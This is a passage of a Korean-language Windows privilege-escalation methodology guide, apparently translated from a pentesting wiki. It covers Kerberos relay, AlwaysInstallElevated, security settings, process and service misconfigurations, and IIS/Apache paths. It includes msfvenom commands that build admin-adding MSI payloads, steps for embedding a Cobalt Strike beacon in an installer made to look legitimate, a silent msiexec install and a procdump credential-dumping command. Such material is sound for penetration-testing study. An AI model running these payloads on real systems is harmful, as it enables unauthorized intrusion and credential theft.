특정 조건에서 Windows **도메인** 환경에 **로컬 권한 상승** 취약점이 존재합니다. 이러한 조건에는 **LDAP 서명이 강제되지 않고** , 사용자에게 **리소스 기반 제한 위임(RBCD)** 을 구성할 수 있는 자체 권한이 있으며, 사용자가 도메인에 컴퓨터를 생성할 수 있는 환경이 포함됩니다. 이러한 **요구 사항**이 **기본 설정**에서 충족된다는 점에 유의해야 합니다.

적절한 COM 서버가 인증하고 릴레이된 보안 주체가 대상 개체에 대한 권한을 보유한 경우, 로컬 Kerberos 릴레이를 통해 낮은 권한의 로그온에서 권한 있는 디렉터리 쓰기로 이어질 수 있습니다. [KrbRelay 문서](https://github.com/cube0x0/KrbRelay)에는 RBCD와 `msDS-KeyCredentialLink`(섀도 자격 증명) LDAP 쓰기가 모두 나와 있으며, KrbRelayUp은 이러한 경로 중 일부를 자동화합니다. RBCD 체인에는 해당 위임 및 대상 개체 권한이 필요하며, 섀도 자격 증명 체인에는 키 자격 증명 쓰기 권한과 인증서 인증 경로를 지원하는 KDC가 필요합니다. 도메인 구성원이라는 사실만으로는 어느 경로도 성립하지 않습니다.

실제 DC의 [LDAP 서명](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) 및 [LDAPS 채널 바인딩](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) 정책, 릴레이된 ID의 개체 ACL, 선택한 COM 클래스의 인증 및 가장 수준을 확인하세요. 호출자의 로그온 유형과 자격 증명 컨텍스트가 중요합니다. WinRM 세션은 대화형 로그온이나 새 자격 증명 로그온과 다르게 동작할 수 있습니다. 방화벽/OXID 라우팅 및 설치된 업데이트도 결과를 바꿀 수 있습니다. 허용적인 정책이나 일치하는 ACL은 검토 대상으로 간주하세요. 수동 열거가 COM 강제 실행, 릴레이 인증 또는 디렉터리 쓰기를 유발해서는 안 됩니다. 컴퓨터 계정의 섀도 자격 증명은 컴퓨터 티켓으로 이어질 수 있으며, 해당 계정에 필요한 디렉터리 복제 권한이 있는 경우에만 별도의 DCSync 경로로 이어질 수 있습니다.

**익스플로잇 찾기** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

공격 흐름에 대한 자세한 내용은 [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>을 확인하세요.

## AlwaysInstallElevated

**이** 두 레지스터가 **활성화되어** (값이 **0x1**) 있으면 모든 권한 수준의 사용자가 **설치**할 수 있습니다. (실행) `*.msi` 파일을 NT AUTHORITY\\**SYSTEM** 권한으로 실행할 수 있습니다.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Metasploit 페이로드

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Meterpreter 세션이 있다면 **`exploit/windows/local/always_install_elevated`** 모듈을 사용해 이 기법을 자동화할 수 있습니다.

### PowerUP

PowerUp의 `Write-UserAddMSI` 명령을 사용하면 현재 디렉터리에 권한 상승용 Windows MSI 바이너리를 만들 수 있습니다. 이 스크립트는 사용자/그룹 추가를 요청하는 미리 컴파일된 MSI 설치 프로그램을 출력합니다(따라서 GUI에 접근할 수 있어야 합니다).

```
Write-UserAddMSI
```

생성된 바이너리를 실행하기만 하면 권한을 상승시킬 수 있습니다.

### <span class="translation-source-anchor" id="msi-wrapper"></span>MSI 래퍼

이 도구를 사용해 MSI 래퍼를 만드는 방법은 이 튜토리얼을 참조하세요. **.bat** 파일을 래핑할 수도 있습니다. **단지** **명령줄을** **실행**하려는 경우라면 말입니다.


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>WIX로 MSI 만들기


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Visual Studio로 MSI 만들기

- Cobalt Strike 또는 Metasploit으로 **새 Windows EXE TCP 페이로드**를 **생성해** `C:\privesc\beacon.exe`에 저장합니다.
- **Visual Studio**를 열고 **새 프로젝트 만들기**를 선택한 다음 검색 상자에 "installer"를 입력합니다. **Setup Wizard** 프로젝트를 선택하고 **다음**을 클릭합니다.
- 프로젝트 이름(예: **AlwaysPrivesc**)을 입력하고 위치로 **`C:\privesc`** 를 지정한 다음 **솔루션과 프로젝트를 같은 디렉터리에 배치**를 선택하고 **만들기**를 클릭합니다.
- 3/4단계(포함할 파일 선택)가 나올 때까지 **다음**을 계속 클릭합니다. **추가**를 클릭하고 방금 생성한 Beacon 페이로드를 선택합니다. 그런 다음 **마침**을 클릭합니다.
- **AlwaysPrivesc** 프로젝트를 **솔루션 탐색기**에서 선택하고 **속성**에서 **TargetPlatform**을 **x86**에서 **x64**로 변경합니다.
  - 설치된 앱을 더 신뢰할 수 있어 보이게 하는 **Author** 및 **Manufacturer** 등의 속성도 변경할 수 있습니다.
- 프로젝트를 마우스 오른쪽 버튼으로 클릭하고 **View > Custom Actions**를 선택합니다.
- **Install**을 마우스 오른쪽 버튼으로 클릭하고 **Add Custom Action**을 선택합니다.
- **Application Folder**를 두 번 클릭하고 **beacon.exe** 파일을 선택한 다음 **OK**를 클릭합니다. 그러면 설치 프로그램을 실행하는 즉시 비컨 페이로드가 실행됩니다.
- **Custom Action Properties**에서 **Run64Bit**을 **True**로 변경합니다.
- 마지막으로 **빌드합니다**.
  - 경고 `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`가 표시되면 플랫폼을 x64로 설정했는지 확인합니다.

### <span class="translation-source-anchor" id="msi-installation"></span>MSI 설치

악성 `.msi` 파일을 **백그라운드에서:** **설치**하려면 다음과 같이 합니다.

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

이 취약점을 악용하려면 다음을 사용할 수 있습니다: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>안티바이러스 및 탐지기

### <span class="translation-source-anchor" id="audit-settings"></span>감사 설정

이 설정은 무엇이 **기록되는지** 결정하므로 주의를 기울여야 합니다.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows 이벤트 전달(WEF)은 로그가 어디로 전송되는지 파악하는 데 유용합니다.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS**는 **로컬 관리자 암호 관리**를 위해 설계되었으며, 도메인에 가입된 컴퓨터마다 암호가 **고유하고 무작위로 생성되며 정기적으로 업데이트되도록** 합니다. 이 암호는 Active Directory에 안전하게 저장되며, ACL을 통해 충분한 권한을 부여받은 사용자만 접근할 수 있습니다. 권한이 있는 사용자는 로컬 관리자 암호를 확인할 수 있습니다.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

활성화되어 있으면 **일반 텍스트 암호가 LSASS** (Local Security Authority Subsystem Service)에 저장됩니다.\
[**이 페이지에서 WDigest에 대해 자세히 알아보기**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>LSA 보호

**Windows 8.1**부터 Microsoft는 신뢰할 수 없는 프로세스가 LSA(Local Security Authority)의 메모리를 **읽거나** 코드를 삽입하려는 시도를 **차단**하여 시스템을 더욱 안전하게 보호하는 향상된 LSA 보호 기능을 도입했습니다.\
[**LSA 보호에 대한 자세한 정보**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>자격 증명 보호

**Credential Guard**는 **Windows 10**에서 도입되었습니다. 이 기능은 패스 더 해시 공격과 같은 위협으로부터 장치에 저장된 자격 증명을 보호합니다. [**Credential Guard에 대한 자세한 정보는 여기에서 확인할 수 있습니다.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>캐시된 자격 증명

**도메인 자격 증명**은 **로컬 보안 기관** (LSA)에서 인증하며 운영 체제 구성 요소에서 사용합니다. 사용자의 로그온 데이터가 등록된 보안 패키지에 의해 인증되면, 일반적으로 해당 사용자의 도메인 자격 증명이 설정됩니다.\
[**캐시된 자격 증명에 대한 자세한 정보**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>사용자 및 그룹

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>사용자 및 그룹 열거

속한 그룹 중 흥미로운 권한을 가진 그룹이 있는지 확인해야 합니다.

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>권한 있는 그룹

**권한 있는 그룹에 속해 있다면 권한을 상승시킬 수 있습니다**. 권한 있는 그룹과 이를 악용해 권한을 상승시키는 방법은 여기에서 알아보세요:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>토큰 조작

이 페이지에서 **토큰**이 무엇인지 **자세히 알아보세요** : [**Windows 토큰**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
다음 페이지에서 **흥미로운 토큰에 대해 알아보고** 이를 악용하는 방법을 확인하세요:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>로그인한 사용자 / 세션

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>홈 폴더

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>비밀번호 정책

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>클립보드 내용 가져오기

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>실행 중인 프로세스

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>파일 및 폴더 권한

먼저 프로세스 목록을 확인하고 **프로세스 명령줄에 암호가 포함되어 있는지 확인하세요**.\
**실행 중인 바이너리를 덮어쓸 수 있는지** 또는 바이너리 폴더에 쓰기 권한이 있어 [**DLL 하이재킹 공격**](dll-hijacking/index.html)을 악용할 수 있는지 확인하세요:

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

실행 중인 [**electron/cef/chromium 디버거**가 있는지 항상 확인하세요. 이를 악용해 권한을 상승시킬 수 있습니다](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

디버거 리스너는 잠깐만 실행될 수 있으므로, 한 번의 수동 포트 스냅샷에서 발견되지 않았다고 해서 노출된 적이 없었다고 단정할 수는 없습니다. 관찰된 리스너가 있다면 해당 PID, 프로세스 소유자, 그리고 권한이 낮은 사용자가 그 리스너에 접근할 수 있는지를 대조해 확인하세요. 애플리케이션 이름이나 디버그 플래그만으로는 사용자 간 코드 실행이 가능하다고 판단할 수 없습니다. 일상적인 열거는 디버거 명령을 보내지 말고 수동적으로 수행하세요.

**프로세스 바이너리의 권한 확인**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**프로세스 바이너리 폴더의 권한 확인(**[**DLL 하이재킹**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Snort 동적 전처리기 디렉터리

Snort 2는 `snort.exe -c <config>`로 선택한 구성에 선언된 `dynamicpreprocessor directory`에서 공유 라이브러리를 로드할 수 있습니다. 다른 계정으로 Snort를 실행하는 예약된 작업이나 서비스의 경우, 해당 구성과 선언된 모듈 디렉터리의 ACL을 확인하세요. 토큰으로 해당 위치에 파일을 만들 수 있다면, 다음에 해당 작업이나 서비스가 모듈을 로드할 때 코드 실행이 가능한지 검토해야 할 경로입니다. 실행 계정의 유효 권한, 활성 구성, 모듈 호환성, 거부 또는 공유 제한을 확인하세요. 디렉터리에 쓰기 권한이 있다는 사실만으로 권한 상승이 입증되는 것은 아닙니다. [Snort 동적 전처리기 문서](https://www.snort.org/documents/dpx-readme)에서는 런타임 모듈 로드를 설명합니다.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>쓰기 가능한 문서 루트를 사용하는 권한 높은 웹 서비스

Windows Apache 설치 환경에서는 서비스의 실행 파일 경로와 실행 계정을 활성 `httpd.conf`에 지정된 `DocumentRoot`와 비교하세요. 일반적인 XAMPP 구성에서는 `C:\xampp\apache\conf\httpd.conf`와 구성된 문서 루트(대개 `C:\xampp\htdocs`)의 ACL을 확인하세요. 권한이 낮은 사용자가 해당 루트에 파일을 만들 수 있고 Apache가 `LocalSystem`으로 실행 중이라면, 서버 측 코드 실행이 호스트의 권한 경계를 넘을 수 있습니다. 서비스가 실행 중인지, 정확한 경로가 제공되는지, 서버 측 핸들러가 해당 파일 형식을 처리하는지 확인하세요. 루트에 쓰기 권한이 있다는 사실만으로 입증되는 것은 파일 생성뿐입니다. 파일을 쓰지 않고 ACL을 확인하세요:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

일반적인 WAMP 설치에서 서비스는 버전이 포함된 `C:\wamp64\bin\apache\apache*\bin\httpd.exe`(또는 32비트 구성의 경우 `C:\wamp\...`)를 가리킬 수 있습니다. 구성 파일은 같은 경로 아래 `conf\httpd.conf`에 있고, 기본 루트는 `C:\wamp64\www` 또는 `C:\wamp\www`입니다. 정확한 서비스 이미지 경로, 실행 계정, 유효한 `DocumentRoot`(`${INSTALL_DIR}` 확장 및 가상 호스트 재정의 포함), 루트의 ACL을 함께 확인하세요. WAMP 디렉터리에 쓰기 권한이 있어도 Apache가 `SYSTEM`으로 실행되거나 제출한 파일을 실행한다는 뜻은 아닙니다. [Apache 문서에서 Windows 서비스가 구성을 선택하는 방식을 설명합니다](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>쓰기 가능한 IIS 루트와 애플리케이션 풀의 네트워크 ID

IIS의 경우, 쓰기 가능한 실제 디렉터리가 `applicationHost.config`에 정의된 **활성 사이트/애플리케이션**에 연결되는지 확인한 다음, 구성된 풀과 서버 측 핸들러를 확인하세요. 제공되는 디렉터리에 배치한 코드는 IIS가 해당 파일 형식을 처리하고 경로에 접근할 수 있는 경우에만 애플리케이션 풀 계정으로 실행됩니다. 쓰기 가능한 디렉터리를 코드 실행으로 간주하기 전에 현재 사용자의 유효한 파일 생성 권한, 사이트의 실행 상태, 핸들러 및 경로별 재정의를 확인하세요.

ASP.NET 동적 컴파일은 별도로 검토해야 할 경로, 즉 애플리케이션의 컴파일 디렉터리에 생성되는 파일을 수반합니다. 기본 위치는 해당 .NET Framework 설치 디렉터리 아래의 `Temporary ASP.NET Files` 디렉터리이지만, 애플리케이션의 `<compilation tempDirectory>` 설정으로 위치를 변경할 수 있습니다. [Microsoft는 위치와 애플리케이션별 하위 디렉터리를 문서화하고](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) 있으며, [애플리케이션 풀이 서로를 신뢰하지 않는 경우 컴파일 디렉터리를 분리할 것을 권장합니다](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). 권한이 낮은 토큰이 **특정** 애플리케이션의 캐시에 있는 생성된 소스 코드를 변경할 수 있다면, 해당 애플리케이션이 더 높은 권한의 [작업자 프로세스 ID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)로 이를 다시 컴파일하는지 확인하세요. 파일 또는 디렉터리 ACL만으로는 코드 실행이 입증되지 않습니다. 캐시를 활성 애플리케이션, 유효 토큰과 ACL, 컴파일 설정, 프로세스 ID, 재컴파일 시점과 대조하세요. 읽기 전용으로 메타데이터를 검토하고, 열거 중에는 컴파일을 트리거하거나 캐시 파일을 변경하지 마세요.

`ApplicationPoolIdentity` 또는 `NetworkService`로 구성된 IIS 풀은 로컬 토큰의 권한이 낮더라도 일반적으로 도메인 리소스에 **호스트 컴퓨터 계정**으로 인증합니다. `LocalSystem`은 이미 로컬에서 높은 권한을 가지며 네트워크에서도 컴퓨터 계정을 사용합니다. `LocalService`는 일반적으로 익명 네트워크 자격 증명을 제시합니다. `SpecificUser` 풀은 대신 구성된 계정을 사용합니다. [Microsoft는 이러한 ID 유형을 문서화하고 있으며](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) [애플리케이션 풀의 네트워크 ID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)도 문서화하고 있습니다. ID 설정을 생략하면 풀 기본값을 상속할 수 있으며, 기본값은 IIS 세대마다 다르므로 풀 이름으로 추측하지 말고 유효한 구성을 확인하세요. 코드 실행이 컴퓨터 계정 네트워크 ID를 사용하는 풀에 도달한다면, 해당 **특정 컴퓨터**의 디렉터리 권한을 평가하세요. [DCSync](../active-directory-methodology/dcsync.md)에는 도메인 명명 컨텍스트에 대한 복제 권한이 필요합니다. 컴퓨터 계정 티켓이나 호스트 역할만으로는 해당 권한이 입증되지 않습니다. 수동 열거 시에는 파일을 업로드하거나, 네트워크 인증을 수행하거나, 티켓을 요청하지 말고 구성과 ACL을 검사해야 합니다.

도우미 프로세스를 시작하는 ASP.NET 핸들러의 소스를 읽을 수 있다면, 요청에서 파생된 값이 인증, 복호화, 유효성 검사, 명령 구성 과정을 어떻게 거치는지 추적하세요. 디코딩된 토큰을 `ProcessStartInfo("cmd", "/c ...")`에 이어 붙이는 핸들러는 셸 메타문자가 명령을 바꾸도록 허용할 수 있습니다. [Microsoft는 `cmd`의 특수 문자를 문서화하고 있습니다](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). 신뢰할 수 없는 호출자가 실제로 디코딩된 값을 제어하고 핸들러에 도달할 수 있는지 확인한 다음, 유효한 애플리케이션 풀 또는 가장된 ID와 자식 프로세스의 ID를 파악하세요. 읽을 수 있는 소스 코드 한 줄, localhost 리스너 또는 토큰 형식의 취약점만으로는 권한 있는 명령 실행이 입증되지 않습니다. 수동 열거 중에는 위조 요청을 보내거나 도우미를 실행하지 말고 소스와 풀 구성을 검토하세요.

Windows의 PHP 서비스에서 요청으로 제어되는 경로를 [`include` 또는 `require`](https://www.php.net/manual/en/function.include.php)에 전달하면, 워커의 ID로 낮은 권한 사용자가 쓸 수 있는 PHP 파일을 평가할 수 있습니다. 요청이 해당 구문에 도달할 수 있는지, 확인된 경로가 낮은 권한 사용자에게는 수정 가능하고 워커에게는 읽기 가능한 파일을 가리키는지, 적용되는 PHP 경로 제한이 include를 허용하는지, 워커가 실제로 더 높은 권한으로 실행되는지 확인하세요. 루프백 리스너나 쓰기 가능한 파일만으로는 이 연쇄가 성립한다고 볼 수 없습니다. 수동 열거 중에는 엔드포인트를 호출하지 말고 소스, 서비스 ID, 파일 ACL을 검사하세요.

### <span class="translation-source-anchor" id="memory-password-mining"></span>메모리에서 암호 마이닝

sysinternals의 **procdump**를 사용하면 실행 중인 프로세스의 메모리 덤프를 만들 수 있습니다. FTP와 같은 서비스는 **메모리에 자격 증명을 평문으로 보관**하므로, 메모리를 덤프해 자격 증명을 읽어 보세요.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>안전하지 않은 GUI 앱

**SYSTEM으로 실행되는 애플리케이션에서는 사용자가 CMD를 실행하거나 디렉터리를 탐색할 수 있습니다.**

예: "Windows 도움말 및 지원"(Windows + F1)을 열고 "명령 프롬프트"를 검색한 다음 "클릭하여 명령 프롬프트 열기"를 클릭합니다.

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>권한 있는 프로젝트 파일 가져오기

하위 사용자가 쓸 수 있는 드롭 디렉터리에서 프로젝트를 자동으로 여는 애플리케이션은 가져오기 프로그램의 계정 권한으로 입력 신뢰 경계를 넘습니다. **정확한 쓰기 가능 경로**, 해당 경로를 여는 프로세스나 작업, 유효한 사용자 ID, 파서 빌드를 검토하세요. [과거 Ghidra 프로젝트 열기/복원 문제](https://github.com/NationalSecurityAgency/ghidra/issues/71)로 인해 프로젝트 메타데이터의 XML 외부 엔터티가 허용되었습니다. Windows에서 네트워크 엔터티는 [아웃바운드 SMB 및 NTLM 정책](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking)이 허용하는 경우 가져오기 계정으로 인증을 유발할 수 있습니다. 이는 자격 증명 노출 가능성을 시사하는 단서이지, 즉시 관리자 권한을 얻는다는 뜻은 아닙니다. 응답을 이용하려면 별도의 승인된 경로나 취약한 경로가 있어야 하며, 현재 빌드는 실제 패치 상태를 기준으로 평가해야 합니다. 수동 열거 중에는 조작된 프로젝트를 열지 마세요. 가져오기 워크플로와 ACL을 검사하세요.

## <span class="translation-source-anchor" id="services"></span>서비스

서비스 제어 관리자(SCM) 개체의 [`SC_MANAGER_CREATE_SERVICE` 권한](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)은 기존 서비스에 대한 권한과 별개입니다. 해당 권한으로 [`OpenSCManager` 읽기 전용 액세스 요청](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw)이 성공하더라도, 이는 검토할 단서일 뿐 새 서비스를 실행할 수 있다는 증거는 아닙니다. [`CreateService`는 핸들을 반환하며](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew), 이 핸들에는 생성 시 요청한 서비스 액세스 권한이 부여됩니다. 나중에 서비스를 다시 열 때는 별도의 액세스 검사가 이루어지며, 원래 핸들을 사용할 수 있었더라도 실패할 수 있습니다. 유효한 로컬 또는 원격 토큰, 허용된 핸들 권한, 서비스 계정, 시작 정책, 실행 파일 경로를 각각 확인하세요. 수동 열거 중에는 서비스를 만들거나 시작하지 마세요.

원격 서비스 설치 경로의 경우, 해당 SCM 권한을 대상의 공유 폴더와 대조하세요. **동일한 네트워크 로그온**으로 해당 공유 폴더에 쓸 수 있는지, 그 기반이 되는 NTFS ACL이 어떤지, 서비스 계정이 실행할 수 있는 로컬 실행 파일 경로가 있는지 확인해야 합니다. SCM 권한이 이례적으로 광범위하고 파일 배치 경로도 존재한다면 비관리자 계정도 이 경계를 넘을 수 있습니다. 관리 공유가 반드시 필요한 것은 아닙니다. 공유 폴더에 쓰기 권한이 있다는 사실만으로, 또는 SCM의 서비스 생성 권한이 있다는 단서만으로는 새 서비스가 더 높은 권한으로 시작할 수 있다고 단정할 수 없습니다.

기존 서비스는 시작, 종료 또는 다른 수명 주기 이벤트에서 보조 실행 파일을 호출할 수 있으며, 해당 보조 파일이 `ImagePath`에 없을 수도 있습니다. 보조 파일 이름이 하위 사용자가 쓸 수 있는 디렉터리에서 확인되고 서비스가 더 높은 권한으로 실행된다면, 누락된 보조 파일은 조건부 교체 후보가 됩니다. **실제 서비스 코드 또는 문서화된 보조 프로그램 호출**, 확인된 실행 파일 경로와 검색 순서, 디렉터리 생성 권한, 서비스 ID, 사용 가능한 수명 주기 트리거를 확인하세요. 서비스 디렉터리에 쓸 수 있거나 파일이 누락되었다는 사실만으로는 서비스가 해당 파일을 불러온다고 단정할 수 없습니다. 수동 검토 중에는 서비스를 시작하거나 중지하지 마세요.

기존 서비스에서 [`SERVICE_START` 권한은 `StartService`에 인수를 전달할 수 있게 합니다](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew). 이는 [`SERVICE_CHANGE_CONFIG` 권한](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)과 별개입니다. 시작 권한을 단순한 제어 권한 이상으로 간주하기 전에 서비스 코드나 문서화된 인터페이스를 검토하세요. 서비스가 호출자가 선택한 인수를 로그 또는 내보내기 경로로 사용한다면, 서비스 ID, 인수에서 쓰기까지의 정확한 흐름, 경로 제한, **생성된 파일**의 권한을 확인하세요. 보호된 디렉터리에 쓰기 권한이 있더라도 해당 파일을 받아들이는 별도의 권한 있는 소비자나 로더가 있어야 권한 상승으로 이어질 수 있습니다. 쓰기 가능한 로그나 시작 권한만으로는 충분하지 않습니다. 수동 인벤토리 수집 중에는 서비스를 시작하거나 테스트 파일을 만들지 않아야 합니다.

NSClient++ 모니터링 에이전트의 경우 읽을 수 있는 `nsclient.ini`는 **구성 검토의 단서**입니다. 웹 자격 증명이 들어 있을 수 있으며, `boot.ini`를 통해 구성을 다른 위치로 리디렉션할 수도 있습니다. 실제 서비스 계정, WEB 리스너와 액세스 정책, 인증된 역할이 설정이나 스크립트를 변경할 수 있는지 확인하세요. 권한 있는 실행을 위해서는 `CheckExternalScripts`(또는 다른 활성화된 실행 경로), 명령을 등록하거나 수정할 수 있는 유효한 권한, 그리고 서비스 ID로 명령을 실행하는 트리거가 추가로 필요합니다. 루프백 전용 리스너도 로컬 사용자가 접근할 수 있지만, 파일 경로, 암호 또는 리스너만으로는 이러한 권한이 입증되지 않습니다. 수동 열거 중에는 비밀 정보를 표시하거나 웹 API를 호출하지 말고 메타데이터와 권한을 검토하세요. [NSClient++ 파일 구조](https://nsclient.org/docs/concepts/file-layout/), [웹 및 스크립트 보안 지침](https://nsclient.org/docs/setup/securing/), [외부 스크립트 구성](https://nsclient.org/docs/reference/check/CheckExternalScripts/)을 참조하세요.

`ImagePath`가 `nssm.exe`인 서비스는 실제 실행 계정과 `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application` 값을 확인하세요. [NSSM은 하위 애플리케이션을 여기에 저장하며](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), `AppDirectory`는 구성된 작업 디렉터리입니다. 래퍼의 권한만으로 서비스의 전체 보안 경계가 정해진다고 판단하기 전에 하위 실행 파일과 상위 디렉터리의 ACL을 확인하세요. 해당 하위 프로세스가 노출하는 로컬 WCF 또는 SOAP 엔드포인트는 별도로 검토할 단서입니다. 권한이 낮은 사용자가 리스너에 접근할 수 있는지, 정확한 작업이 해당 사용자의 입력을 받는지, 하위 서비스 프로세스가 더 높은 권한의 ID로 안전하지 않은 작업을 실행하는지 확인하세요. 서비스 계정, 엔드포인트 URL 또는 쓰기 가능한 경로만으로는 권한 상승이 입증되지 않습니다. 수동 열거 중에는 서비스 작업을 호출하지 마세요.

사용자 지정 WCF 작업의 경우 호출자가 제어하는 문자열이 PowerShell 런스페이스에 전달되는지 추적하세요. [`Pipeline.Commands.AddScript`는 스크립트 텍스트를 추가하고](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), 그리고 [`Pipeline.Invoke`는 파이프라인을 실행합니다](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). [Windows 전송 자격 증명을 사용하는 `netTcpBinding`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding)은 클라이언트를 인증하지만, **특정** 작업을 호출할 권한이 있는지와 런스페이스의 유효 ID는 별도로 확인해야 합니다. 권한이 낮은 호출자의 입력이 더 높은 서비스 ID로 실행되는 `AddScript`에 도달하는 경로는 코드 실행 경계입니다. 리스닝 포트, 인증된 클라이언트 또는 관련 없는 어셈블리의 사용되지 않는 메서드만으로는 입증되지 않습니다. 열거 중에는 엔드포인트를 호출하지 말고 배포된 서비스, 계약, 권한 부여 및 가장 설정을 정적으로 검토하세요.

